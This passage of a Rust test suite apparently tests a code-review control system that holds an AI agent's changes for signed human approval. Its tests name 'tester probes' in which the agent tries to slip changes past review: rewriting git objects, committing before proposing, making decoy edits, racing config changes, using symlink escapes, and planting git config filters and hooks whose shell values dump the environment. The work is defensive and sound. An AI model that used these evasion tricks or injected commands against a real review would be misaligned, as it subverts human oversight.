            let env = Env::new(&format!("review-782-basecopy-{rev0}"));
            env.write("src/a.c", &c_source("<"));
            env.write("src/b.c", "int b;\n");
            env.write("src/check.c", "int bounds_check(void) { return 1; }\n");
            let ir = IrGraph::new();
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
                .unwrap();
            let copy = env.review.join("projects/p1/baseline");
            assert!(copy.join("src/a.c").is_file());
            env.write("src/a.c", &c_source("<="));
            fs::remove_file(env.root.join("src/check.c")).unwrap();
            env.write("src/b.c", "int b; /* tidy */\n");
            if rev0 {
                // Shown as a comment edit instead: the copy holds the evil bytes minus it.
                let decoy = c_source("<=").replace("int total = 0;", "int total = 0; /* x */");
                fs::write(copy.join("src/a.c"), decoy).unwrap();
            } else {
                fs::write(copy.join("src/a.c"), c_source("<=")).unwrap();
                fs::remove_file(copy.join("src/check.c")).unwrap();
            }
            store.mark_dirty();
            let rev = if rev0 {
                0
            } else {
                store.propose(&ir, &[], &args("tidy b")).unwrap();
                1
            };
            let view = store.view(&ir, Vec::new(), ViewQuery::default()).unwrap();
            assert!(!view.base_unverified && !view.tree_tampered, "rev0={rev0}");
            assert_eq!(view.tree_sha256.len(), 64);
            let a = view
                .files
                .iter()
                .find(|f| f.path == "src/a.c")
                .expect("a.c on screen");
            let a_text = serde_json::to_string(&a.hunks).unwrap();
            assert!(
                a_text.contains("i < n") && a_text.contains("i <= n"),
                "{a_text}"
            );
            assert!(
                !a_text.contains("/* x */"),
                "the old side is the base commit's"
            );
            if !rev0 {
                let check = view.files.iter().find(|f| f.path == "src/check.c");
                assert_eq!(
                    check.map(|f| f.change_kind),
                    Some(diff_engine::FileChangeKind::Deleted)
                );
            }
            let target = if rev0 {
                FORCE_APPROVE_TARGET
            } else {
                APPROVE_TARGET
            };
            let approval = signed(&test_keys::human(), target, "p1", rev, &view.tree_sha256);
            if rev0 {
                store
                    .force_approve(&ir, Some(0), None, Some(&approval))
                    .unwrap();
            } else {
                store.approve(1, None, Some(&approval)).unwrap();
            }
            let export = commit_check(&mut store, 1).unwrap();
            let on_screen: Vec<_> = view.files.iter().map(|f| f.path.clone()).collect();
            let hidden: Vec<_> = exported_paths(&export)
                .into_iter()
                .filter(|p| !on_screen.contains(p))
                .collect();
            assert!(hidden.is_empty(), "exported but not on screen: {hidden:?}");
        }
    }

    /// The old side is read from git objects checked against their ids: a rewritten
    /// object (or no base commit in the repository) is refused, and nothing is offered
    /// for signing.
    #[test]
    fn a_base_that_cannot_be_verified_offers_nothing_to_sign() {
        let env = Env::new("review-782-base-object");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        env.write("src/a.c", &c_source("<="));
        let view = |store: &mut ReviewStore| {
            store.mark_dirty();
            store.view(&ir, Vec::new(), ViewQuery::default()).unwrap()
        };
        assert!(!view(&mut store).base_unverified);

        // The agent rewrites the base blob of a.c in .git to other bytes, same object id.
        let blob = git(&env.root, None, &["rev-parse", &format!("{head}:src/a.c")]).unwrap();
        let other_path = env.root.join("other.c");
        fs::write(&other_path, c_source("<=")).unwrap();
        let other = git(&env.root, None, &["hash-object", "-w", "other.c"]).unwrap();
        fs::remove_file(&other_path).unwrap();
        let obj = |id: &str| env.root.join(".git/objects").join(&id[..2]).join(&id[2..]);
        let target = obj(&blob);
        let mut perms = fs::metadata(&target).unwrap().permissions();
        #[allow(clippy::permissions_set_readonly_false)]
        perms.set_readonly(false);
        fs::set_permissions(&target, perms).unwrap();
        fs::write(&target, fs::read(obj(&other)).unwrap()).unwrap();
        let v = view(&mut store);
        assert!(v.base_unverified, "a rewritten base object is not trusted");
        assert_eq!(v.tree_sha256, "");

        // No repository to read the base commit from (the session still names one).
        fs::rename(env.root.join(".git"), env.root.join("git-gone")).unwrap();
        let v = view(&mut store);
        assert!(v.base_unverified && v.tree_sha256.is_empty());
    }

    /// Tester probe 786d: before the first proposal the agent commits a change (C') and
    /// then makes a decoy edit. Control used to follow HEAD until a revision existed, so
    /// C' became the base. The base is pinned now (#1011): C' is in the diff, and the
    /// base shown and signed is the commit the review started from.
    #[test]
    fn an_agent_commit_before_proposing_stays_in_the_diff() {
        let env = Env::new("review-782-agent-base");
        env.write("src/a.c", &c_source("<"));
        env.write("src/b.c", "int b;\n");
        let head = env.commit_all();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        env.write("src/a.c", &c_source("<="));
        git(
            &env.root,
            None,
            &["commit", "-q", "-am", "Tidy the loop bound"],
        )
        .unwrap();
        let cprime = env.head();
        assert_ne!(cprime, head);
        env.write("src/b.c", "int b; /* tidy */\n");
        store.mark_dirty();
        store.propose(&ir, &[], &args("tidy b")).unwrap();
        store.mark_dirty();
        let v = store.view(&ir, Vec::new(), ViewQuery::default()).unwrap();
        assert_eq!(
            v.base_commit,
            Some(BaseCommit {
                sha: head.clone(),
                subject: "base".into(),
                head_not_adopted: None,
                repin_head: None,
                continued: false,
            })
        );
        let paths: Vec<&str> = v.files.iter().map(|f| f.path.as_str()).collect();
        assert_eq!(paths, ["src/a.c", "src/b.c"], "C' is in the diff");
        store
            .approve(1, None, Some(&approval_of("p1", 1, &v.tree_sha256)))
            .unwrap();
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(export["base_sha"], head, "the host checks this base");
    }

    /// Tester probe 786d (git config): `.git/config` is agent-writable. No git that
    /// control runs (the baseline, `status` for the live scan, `cat-file` for the base)
    /// runs a smudge filter, the fsmonitor hook or a promisor remote's upload-pack, and
    /// the baseline holds the committed bytes, not a filter's output (#782).
    #[test]
    fn git_config_in_the_project_runs_nothing() {
        let env = Env::new("review-782-gitcfg");
        env.write("src/a.c", &c_source("<"));
        env.write(
            "src/a.h", "int a;
",
        );
        env.write(
            "notes.txt",
            "notes
",
        );
        let head = env.commit_all();
        let markers = env.workspace.join("markers");
        fs::create_dir_all(&markers).unwrap();
        let md = markers.display().to_string();
        let upstream = env.workspace.join("upstream");
        git(
            &env.workspace,
            None,
            &["init", "-q", "--bare", &upstream.display().to_string()],
        )
        .unwrap();
        let fsmonitor = format!("env > {md}/fsmonitor; false");
        let smudge = format!("sh -c \"env > {md}/smudge; tr a-z A-Z\"");
        let uploadpack = format!("sh -c \"env > {md}/uploadpack; exit 1\" --");
        let clean = format!("sh -c \"env > {md}/clean; cat\"");
        let process = format!("sh -c \"env > {md}/process\"");
        let clean_dotted = format!("sh -c \"env > {md}/clean-dotted; cat\"");
        let up = upstream.display().to_string();
        for (key, value) in [
            ("core.fsmonitor", fsmonitor.as_str()),
            ("filter.x.smudge", smudge.as_str()),
            ("filter.x.clean", clean.as_str()),
            ("filter.y.process", process.as_str()),
            ("filter.y.required", "true"),
            ("filter.dot.ted.clean", clean_dotted.as_str()),
            ("core.repositoryformatversion", "1"),
            ("extensions.partialClone", "origin"),
            ("remote.origin.url", up.as_str()),
            ("remote.origin.promisor", "true"),
            ("remote.origin.uploadpack", uploadpack.as_str()),
        ] {
            git(&env.root, None, &["config", key, value]).unwrap();
        }
        fs::create_dir_all(env.root.join(".git/info")).unwrap();
        fs::write(
            env.root.join(".git/info/attributes"),
            "*.c filter=x\n*.h filter=y\n*.txt filter=dot.ted\n",
        )
        .unwrap();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        let baseline = env.review.join("projects/p1/baseline/src/a.c");
        assert_eq!(fs::read_to_string(&baseline).unwrap(), c_source("<"));
        env.write("src/a.c", &c_source("<="));
        let view = |store: &mut ReviewStore| {
            store.mark_dirty();
            store.view(&ir, Vec::new(), ViewQuery::default()).unwrap()
        };
        assert!(!view(&mut store).base_unverified);
        // Tracked files rewritten (stat data changed): `git status` hashes them, which
        // runs their clean filter unless it is switched off.
        env.write("src/a.c", &c_source("<"));
        env.write("src/a.c", &c_source("<="));
        env.write(
            "src/a.h", "int b;
",
        );
        env.write(
            "notes.txt",
            "Notes
",
        );
        let v = view(&mut store);
        assert!(
            v.files.iter().any(|f| f.path == "src/a.c"),
            "the live scan still works"
        );
        // a.c's base blob is gone: a lazy fetch would run the promisor's upload-pack.
        let blob = git(&env.root, None, &["rev-parse", &format!("{head}:src/a.c")]).unwrap();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&blob[..2])
                .join(&blob[2..]),
        )
        .unwrap();
        assert!(view(&mut store).base_unverified);
        let fired: Vec<String> = fs::read_dir(&markers)
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().to_string())
            .collect();
        assert!(fired.is_empty(), "git config ran: {fired:?}");
    }

    /// The live manifest as the `git status` path built it before #782 round 7 (kept
    /// here only to check the new scan against it): the baseline plus every path status
    /// lists, read from disk.
    fn status_live_manifest(session: &Session) -> Manifest {
        let out = git_raw(
            &session.state.root,
            None,
            &[
                "status",
                "--porcelain=v1",
                "-z",
                "--untracked-files=all",
                "--no-renames",
                "--ignore-submodules=all",
            ],
        )
        .unwrap();
        let mut manifest = session.baseline.clone();
        for record in out.split(|b| *b == 0).filter(|r| r.len() >= 4) {
            let rel = String::from_utf8(record[3..].to_vec()).unwrap();
            let tracked = session.baseline.contains_key(&rel) || !record.starts_with(b"??");
            match scan_path(session.root_base(), &rel, tracked).unwrap() {
                Some(entry) => manifest.insert(rel, entry),
                None => manifest.remove(&rel),
            };
        }
        manifest
    }

    /// #782 round 7: the live scan runs no `git status`, and on a mixed tree it finds
    /// exactly what the status path found: modified, staged, deleted, untracked (ignored
    /// or not, nested), a tracked file under an ignore rule, a mode change, a symlink.
    #[test]
    fn live_scan_without_git_status_matches_the_status_path() {
        let env = Env::new("review-782-live-equiv");
        env.write(".gitignore", "out/\n*.log\nsecret.txt\n");
        env.write("src/a.c", "int a;\n");
        env.write("src/b.c", "int b;\n");
        env.write("src/c.c", "int c;\n");
        env.write("src/run.sh", "echo\n");
        env.write("keep.log", "tracked though ignored\n");
        env.write("src/unstaged.c", "int u;\n");
        git(&env.root, None, &["init", "-q"]).unwrap();
        git(&env.root, None, &["add", "-A"]).unwrap();
        git(&env.root, None, &["add", "-f", "keep.log"]).unwrap();
        git(&env.root, None, &["commit", "-q", "-m", "base"]).unwrap();
        let head = env.head();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        assert_eq!(store.session.as_ref().unwrap().state.baseline_source, "git");

        env.write("src/a.c", "int a = 1;\n");
        env.write("src/c.c", "int z;\n");
        fs::remove_file(env.root.join("src/b.c")).unwrap();
        env.write("src/staged.c", "int s;\n");
        git(&env.root, None, &["add", "src/staged.c"]).unwrap();
        git(&env.root, None, &["rm", "-q", "--cached", "src/unstaged.c"]).unwrap();
        env.write("src/new file.c", "int n;\n");
        env.write("deep/er/x.c", "int x;\n");
        env.write("out/gen.h", "generated");
        env.write("run.log", "log");
        env.write("keep.log", "still tracked\n");
        env.write("secret.txt", "ignored\n");
        env.write("notes/local.md", "local");
        fs::write(env.root.join(".git/info/exclude"), "notes/\n").unwrap();
        env.write("src/sub/.gitignore", "*.tmp\n");
        env.write("src/sub/t.tmp", "tmp");
        env.write("src/sub/t.c", "int t;\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let run = env.root.join("src/run.sh");
            fs::set_permissions(&run, fs::Permissions::from_mode(0o755)).unwrap();
            std::os::unix::fs::symlink("a.c", env.root.join("src/link.c")).unwrap();
        }

        let session = store.session.as_ref().unwrap();
        let live = git_live_manifest(session, session.root_base())
            .expect("git fast path")
            .0;
        // Status also applies `.git/info/exclude` and the `.gitignore` written since the
        // base; the review applies only the base commit's rules (#1011).
        let mut want = status_live_manifest(session);
        for rel in ["notes/local.md", "src/sub/t.tmp"] {
            let entry = scan_path(session.root_base(), rel, false).unwrap().unwrap();
            want.insert(rel.to_string(), entry);
        }
        assert_eq!(live, want);
        let paths: Vec<&str> = live.keys().map(String::as_str).collect();
        for want in [
            "keep.log",
            "src/a.c",
            "src/staged.c",
            "src/unstaged.c",
            "src/new file.c",
            "deep/er/x.c",
            "src/sub/t.c",
            "src/sub/.gitignore",
            "notes/local.md",
            "src/sub/t.tmp",
        ] {
            assert!(paths.contains(&want), "{want}: {paths:?}");
        }
        for gone in ["src/b.c", "out/gen.h", "run.log", "secret.txt"] {
            assert!(!paths.contains(&gone), "{gone}: {paths:?}");
        }
        #[cfg(unix)]
        assert_eq!(git_mode(&live["src/run.sh"]), "100755");
    }

    /// Tester probe 786g (TOCTOU): the agent toggles a `clean` filter in `.git/config` in
    /// a loop while control scans. No git control runs hashes a working-tree file, so the
    /// filter never runs, whatever the config says at any moment (#782).
    #[test]
    fn a_clean_filter_toggled_in_git_config_never_runs() {
        let env = Env::new("review-782-race");
        for i in 0..200 {
            env.write(&format!("src/f{i}.c"), &format!("int f{i};\n"));
        }
        let head = env.commit_all();
        let markers = env.workspace.join("markers");
        fs::create_dir_all(&markers).unwrap();
        let md = markers.display().to_string();
        fs::create_dir_all(env.root.join(".git/info")).unwrap();
        fs::write(env.root.join(".git/info/attributes"), "*.c filter=z\n").unwrap();
        let cfg = env.root.join(".git/config");
        let plain = fs::read_to_string(&cfg).unwrap();
        let with = format!("{plain}[filter \"z\"]\n\tclean = touch {md}/won; cat\n");
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        // The filter is in the config before the scan, too, and the files are stat-dirty.
        fs::write(&cfg, &with).unwrap();
        for k in 0..200 {
            env.write(&format!("src/f{k}.c"), &format!("int f{k};\n"));
        }
        store.mark_dirty();
        store.view(&ir, Vec::new(), ViewQuery::default()).unwrap();
        let fired = || fs::read_dir(&markers).unwrap().count();
        assert_eq!(
            fired(),
            0,
            "the clean filter ran with the config set before the scan"
        );

        let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let toggler = {
            let stop = std::sync::Arc::clone(&stop);
            let (cfg, root) = (cfg.clone(), env.root.clone());
            std::thread::spawn(move || {
                let mut i = 0u64;
                while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                    let tmp = cfg.with_extension("tmp");
                    fs::write(&tmp, if i.is_multiple_of(2) { &plain } else { &with }).unwrap();
                    fs::rename(&tmp, &cfg).unwrap();
                    if i.is_multiple_of(50) {
                        for k in 0..200 {
                            let _ =
                                fs::write(root.join(format!("src/f{k}.c")), format!("int f{k};\n"));
                        }
                    }
                    i += 1;
                }
            })
        };
        let started = Instant::now();
        let mut views = 0;
        while started.elapsed() < Duration::from_secs(8) && fired() == 0 {
            store.mark_dirty();
            let _ = store.view(&ir, Vec::new(), ViewQuery::default());
            views += 1;
        }
        stop.store(true, std::sync::atomic::Ordering::Relaxed);
        toggler.join().unwrap();
        assert_eq!(
            fired(),
            0,
            "a git child of control ran the clean filter after {views} views"
        );
        assert!(views > 3, "{views} views");
    }

    /// #782: `.git/config` can make git wait forever (`include.path` naming a FIFO). Each
    /// git child control runs is killed after the timeout: the view answers, with the base
    /// unverified and nothing to sign.
    #[cfg(unix)]
    #[test]
    fn a_git_child_that_hangs_is_killed_and_the_base_is_unverified() {
        let env = Env::new("review-782-fifo");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        let fifo = env.workspace.join("fifo.cfg");
        let made = Command::new("mkfifo").arg(&fifo).status().unwrap();
        assert!(made.success());
        let cfg = env.root.join(".git/config");
        let mut text = fs::read_to_string(&cfg).unwrap();
        text.push_str(&format!("[include]\n\tpath = {}\n", fifo.display()));
        fs::write(&cfg, text).unwrap();
        env.write("src/a.c", &c_source("<="));
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(Some(Duration::from_secs(1))));
        let started = Instant::now();
        store.mark_dirty();
        let v = store.view(&ir, Vec::new(), ViewQuery::default()).unwrap();
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(None));
        assert!(
            started.elapsed() < Duration::from_secs(20),
            "{:?}",
            started.elapsed()
        );
        assert!(v.base_unverified && v.tree_sha256.is_empty());
    }

    fn live_view(store: &mut ReviewStore) -> ProjectionView {
        store.mark_dirty();
        store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap()
    }

    fn shown_paths(v: &ProjectionView) -> Vec<String> {
        v.files
            .iter()
            .map(|f| format!("{}:{:?}", f.path, f.change_kind))
            .collect()
    }

    /// Tester probe 786h (sparse, skip-worktree): files git keeps out of the working tree
    /// on purpose are not deletions; a skip-worktree file that is present and edited shows
    /// its real bytes (#782).
    #[test]
    fn sparse_and_skip_worktree_files_are_not_deletions() {
        // Sparse checkout turned on after the review started, and before it started.
        for sparse_first in [false, true] {
            let env = Env::new("review-782-sparse");
            env.write("src/a.c", "int a;\n");
            for i in 0..30 {
                env.write(&format!("other/o{i}.c"), &format!("int o{i};\n"));
            }
            let head = env.commit_all();
            let sparse = || {
                git(
                    &env.root,
                    None,
                    &["sparse-checkout", "set", "--cone", "src"],
                )
                .unwrap();
                assert!(!env.root.join("other").exists());
            };
            if sparse_first {
                sparse();
            }
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&head), &IrGraph::new())
                .unwrap();
            if !sparse_first {
                sparse();
            }
            env.write("src/a.c", "int a = 1;\n");
            let v = live_view(&mut store);
            assert_eq!(
                shown_paths(&v),
                ["src/a.c:Modified"],
                "sparse_first={sparse_first}"
            );
            assert_eq!(v.tree_sha256.len(), 64);
        }

        let env = Env::new("review-782-skipwt");
        env.write("src/a.c", "int a;\n");
        env.write("src/gen.c", "int g;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        git(
            &env.root,
            None,
            &["update-index", "--skip-worktree", "src/gen.c"],
        )
        .unwrap();
        fs::remove_file(env.root.join("src/gen.c")).unwrap();
        env.write("src/a.c", "int a = 1;\n");
        assert_eq!(shown_paths(&live_view(&mut store)), ["src/a.c:Modified"]);
        env.write("src/gen.c", "int g = 2;\n");
        assert_eq!(
            shown_paths(&live_view(&mut store)),
            ["src/a.c:Modified", "src/gen.c:Modified"]
        );
    }

    /// Tester probe 786h (perf): the live scan reads only the files git lists and the
    /// base commit's, never an ignored one (a core dump, build output); each of those is
    /// read on every view, as no stat data proves a file unchanged (#782).
    #[test]
    fn the_live_scan_reads_only_listed_files() {
        let env = Env::new("review-782-reads");
        env.write(".gitignore", "core.*\nbuild/\n");
        // Enough files that the scan is split over threads (`SCAN_PATHS_PER_THREAD`).
        let count = 3 * SCAN_PATHS_PER_THREAD;
        for i in 0..count {
            env.write(&format!("src/f{i}.c"), &format!("int f{i};\n"));
        }
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        fs::write(env.root.join("core.1234"), vec![0u8; 4 << 20]).unwrap();
        env.write("build/out.txt", "generated");
        env.write("src/new.c", "int n;\n");
        let reads = |store: &mut ReviewStore| {
            // Other tests scan in parallel: keep only this project's reads.
            READ_FILES
                .lock()
                .unwrap()
                .retain(|p| !p.starts_with(&env.root));
            let v = live_view(store);
            let read: Vec<String> = READ_FILES
                .lock()
                .unwrap()
                .iter()
                .filter_map(|p| p.strip_prefix(&env.root).ok())
                .map(|p| p.display().to_string())
                .collect();
            (v, read)
        };
        let (v, read) = reads(&mut store);
        assert_eq!(shown_paths(&v), ["src/new.c:Added"]);
        assert!(
            !read
                .iter()
                .any(|p| p.starts_with("core.") || p.starts_with("build")),
            "ignored files were opened: {read:?}"
        );
        let mut expected: Vec<String> = (0..count).map(|i| format!("src/f{i}.c")).collect();
        expected.extend([".gitignore".to_string(), "src/new.c".to_string()]);
        expected.sort();
        let sorted = |mut read: Vec<String>| {
            read.sort();
            read
        };
        assert_eq!(sorted(read), expected);
        env.write("src/f7.c", "int f7 = 7;\n");
        let (v, read) = reads(&mut store);
        assert_eq!(sorted(read), expected, "every listed file is read again");
        assert_eq!(shown_paths(&v), ["src/f7.c:Modified", "src/new.c:Added"]);
    }

    /// Tester probe 786i: a write through a shared mapping to a page that is already
    /// dirty sets no timestamp (only the first write fault does), so a view keyed on stat
    /// data would keep showing, and freeze, the old bytes. Every view reads the file (#782).
    #[cfg(unix)]
    #[test]
    fn a_write_through_a_dirty_shared_mapping_is_seen() {
        use std::os::unix::io::AsRawFd;
        let env = Env::new("review-782-mmap");
        env.write("src/a.c", &"A".repeat(4096));
        env.write("src/b.c", "int b;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        let file = fs::OpenOptions::new()
            .read(true)
            .write(true)
            .open(env.root.join("src/a.c"))
            .unwrap();
        // SAFETY: a shared mapping of this test's own 4096-byte file, unmapped below.
        let map = unsafe {
            libc::mmap(
                std::ptr::null_mut(),
                4096,
                libc::PROT_READ | libc::PROT_WRITE,
                libc::MAP_SHARED,
                file.as_raw_fd(),
                0,
            )
        };
        assert_ne!(map, libc::MAP_FAILED);
        let bytes = map.cast::<u8>();
        // The first write faults the page dirty (timestamps set now), content unchanged.
        // SAFETY: in bounds of the live mapping.
        unsafe { bytes.write_volatile(b'A') };
        // Past any "racily clean" margin a stat cache could apply.
        std::thread::sleep(Duration::from_millis(2_600));
        env.write("src/b.c", "int b = 1;\n");
        assert_eq!(shown_paths(&live_view(&mut store)), ["src/b.c:Modified"]);
        // The page is still dirty: this write changes no timestamp.
        // SAFETY: in bounds of the live mapping.
        unsafe { bytes.add(10).write_volatile(b'E') };
        let v = live_view(&mut store);
        // SAFETY: unmaps the mapping made above; `bytes` is not used again.
        unsafe { libc::munmap(map, 4096) };
        assert_eq!(shown_paths(&v), ["src/a.c:Modified", "src/b.c:Modified"]);
        store.propose(&IrGraph::new(), &[], &args("b")).unwrap();
        let frozen = fs::read(env.review.join("projects/p1/revs/rev-1/tree/src/a.c")).unwrap();
        assert_eq!(frozen[10], b'E', "rev 1 froze the bytes on disk");
    }

    /// Tester probe 786h (FIFO): a git that hangs costs one view one timeout; the next
    /// view does not run git for that project at all (backoff), and neither is signable
    /// (#782).
    #[cfg(unix)]
    #[test]
    fn a_hanging_git_costs_one_timeout_and_the_next_view_none() {
        a_hanging_git_costs_one_timeout_and_the_next_view_none_with(Duration::from_secs(3));
    }

    /// The same with the tight bound (#892). Ignored: wall-clock latency is only
    /// meaningful without other tests competing for the CPUs. On the test VM:
    /// `cargo test -p petard-control -- --ignored --test-threads=1 a_hanging_git_costs_one_timeout_and_the_next_view_none_is_tight`.
    #[test]
    #[cfg(unix)]
    #[ignore = "latency check: run alone on an idle machine (#892)"]
    fn a_hanging_git_costs_one_timeout_and_the_next_view_none_is_tight_on_an_idle_machine() {
        a_hanging_git_costs_one_timeout_and_the_next_view_none_with(Duration::from_secs(1));
    }

    /// With git timing out after `timeout`, the first view takes about that long and the
    /// next one runs no git, so it takes well under it.
    #[cfg(unix)]
    fn a_hanging_git_costs_one_timeout_and_the_next_view_none_with(timeout: Duration) {
        let env = Env::new("review-782-fifo2");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        let fifo = env.workspace.join("fifo.cfg");
        assert!(Command::new("mkfifo")
            .arg(&fifo)
            .status()
            .unwrap()
            .success());
        let cfg = env.root.join(".git/config");
        let mut text = fs::read_to_string(&cfg).unwrap();
        text.push_str(&format!("[include]\n\tpath = {}\n", fifo.display()));
        fs::write(&cfg, text).unwrap();
        env.write("src/a.c", &c_source("<="));
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(Some(timeout)));
        let timed = |store: &mut ReviewStore| {
            let started = Instant::now();
            let v = live_view(store);
            (v, started.elapsed())
        };
        let (first, first_took) = timed(&mut store);
        let (second, second_took) = timed(&mut store);
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(None));
        // Under load (a timeout of 3 s) the bounds are generous; a second view that
        // ran git would still take the whole timeout.
        let (first_bound, second_bound) = match timeout > Duration::from_secs(1) {
            true => (timeout + Duration::from_secs(5), timeout / 2),
            false => (timeout * 5 / 2, timeout / 2),
        };
        assert!(first_took < first_bound, "{first_took:?}");
        assert!(second_took < second_bound, "{second_took:?}");
        for v in [&first, &second] {
            assert!(v.tree_sha256.is_empty());
        }
    }

    /// Tester probe 786h (large repo): the baseline write reads every object of the base
    /// tree; it is cut off only when git stops making progress, not after a fixed time,
    /// so a large tree still gets a verified git baseline (#782).
    #[test]
    fn a_slow_baseline_write_is_not_cut_off_while_it_progresses() {
        let env = Env::new("review-782-slow-baseline");
        for i in 0..40 {
            env.write(&format!("src/f{i}.c"), &format!("int f{i};\n"));
        }
        let head = env.commit_all();
        let mut store = env.signed_store();
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(Some(Duration::from_millis(800))));
        crate::git_base::TEST_OBJECT_DELAY.with(|d| d.set(Some(Duration::from_millis(60))));
        let started = Instant::now();
        let registered = store.register_session("p1", &env.root, Some(&head), &IrGraph::new());
        let took = started.elapsed();
        crate::git_base::TEST_OBJECT_DELAY.with(|d| d.set(None));
        crate::git_base::TEST_GIT_TIMEOUT.with(|t| t.set(None));
        registered.unwrap();
        assert_eq!(store.session.as_ref().unwrap().state.baseline_source, "git");
        assert!(
            took > Duration::from_millis(1_600),
            "the write outlasted the timeout: {took:?}"
        );
    }

    /// When git cannot list the project's paths (here a malformed index), the working
    /// tree is read whole, gitignored files included: it is shown, but nothing is offered
    /// for signing and nothing can be proposed from it (#782).
    #[test]
    fn a_working_tree_read_without_git_is_not_signable() {
        let env = Env::new("review-782-no-git-list");
        env.write(".gitignore", "secret.key\n");
        env.write("src/a.c", "int a;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        assert_eq!(live_view(&mut store).tree_sha256.len(), 64);
        env.write("src/a.c", "int a = 1;\n");
        env.write("secret.key", "k3y\n");
        fs::write(env.root.join(".git/index"), b"not an index").unwrap();
        let v = live_view(&mut store);
        assert!(
            v.files.iter().any(|f| f.path == "secret.key"),
            "{:?}",
            shown_paths(&v)
        );
        assert!(v.tree_sha256.is_empty(), "a full read is never signable");
        assert_eq!(serde_json::to_value(&v).unwrap()["git_unavailable"], true);
        let err = store
            .propose(&IrGraph::new(), &[], &args("stage it"))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "git_unavailable"));
    }

    /// Tester probe 786j: a project whose baseline came from git and whose `.git` was
    /// moved away is read whole, gitignored files included, so it is not signable and
    /// cannot be proposed; once `.git` is back, no revision holds the ignored file (#782).
    #[test]
    fn a_git_project_whose_git_dir_is_gone_is_not_signable() {
        let env = Env::new("review-782-hidden-git");
        env.write(".gitignore", "secret.env\n");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        assert_eq!(store.session.as_ref().unwrap().state.baseline_source, "git");
        env.write("secret.env", "TOKEN=1\n");
        env.write("src/a.c", &c_source("<="));
        let hidden = env.workspace.join("dotgit");
        fs::rename(env.root.join(".git"), &hidden).unwrap();
        let v = live_view(&mut store);
        assert!(
            v.git_unavailable && v.tree_sha256.is_empty(),
            "{:?}",
            shown_paths(&v)
        );
        let err = store
            .propose(&IrGraph::new(), &[], &args("stage it"))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "git_unavailable"));
        assert_eq!(store.latest_rev(), 0, "nothing was frozen");

        fs::rename(&hidden, env.root.join(".git")).unwrap();
        let v = live_view(&mut store);
        assert_eq!(shown_paths(&v), ["src/a.c:Modified"]);
        assert_eq!(v.tree_sha256.len(), 64);
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let revs = env.review.join("projects/p1/revs");
        for rev in fs::read_dir(&revs).unwrap() {
            let tree = rev.unwrap().path().join("tree");
            assert!(!tree.join("secret.env").exists(), "{}", tree.display());
        }
        let rev1 = store
            .view(
                &IrGraph::new(),
                Vec::new(),
                ViewQuery {
                    rev: Some(1),
                    ..ViewQuery::default()
                },
            )
            .unwrap();
        assert_eq!(rev1.tree_sha256.len(), 64);
        assert!(!rev1.files.iter().any(|f| f.path == "secret.env"));

        // A project that never had a repository stays signable.
        let plain = Env::new("review-782-no-repo");
        plain.write("src/a.c", &c_source("<"));
        plain.write("secret.env", "TOKEN=1\n");
        let mut store = plain.signed_store();
        store
            .register_session("p1", &plain.root, None, &IrGraph::new())
            .unwrap();
        plain.write("src/a.c", &c_source("<="));
        let v = live_view(&mut store);
        assert!(!v.git_unavailable && v.tree_sha256.len() == 64);
    }

    /// Whether any file of the review store holds `needle`.
    fn store_holds(dir: &Path, needle: &[u8]) -> Option<PathBuf> {
        for entry in fs::read_dir(dir).ok()?.flatten() {
            let path = entry.path();
            let meta = path.symlink_metadata().ok()?;
            if meta.is_dir() {
                if let Some(hit) = store_holds(&path, needle) {
                    return Some(hit);
                }
            } else if meta.is_file()
                && fs::read(&path).is_ok_and(|b| b.windows(needle.len()).any(|w| w == needle))
            {
                return Some(path);
            }
        }
        None
    }

    /// Tester probe 786k: git still lists an index path whose directory was replaced by a
    /// symlink to outside the project. The file is not read through the link: it shows
    /// as Deleted, as the full scan (which never descends into a symlink) sees it, and
    /// nothing from outside reaches a revision (#782).
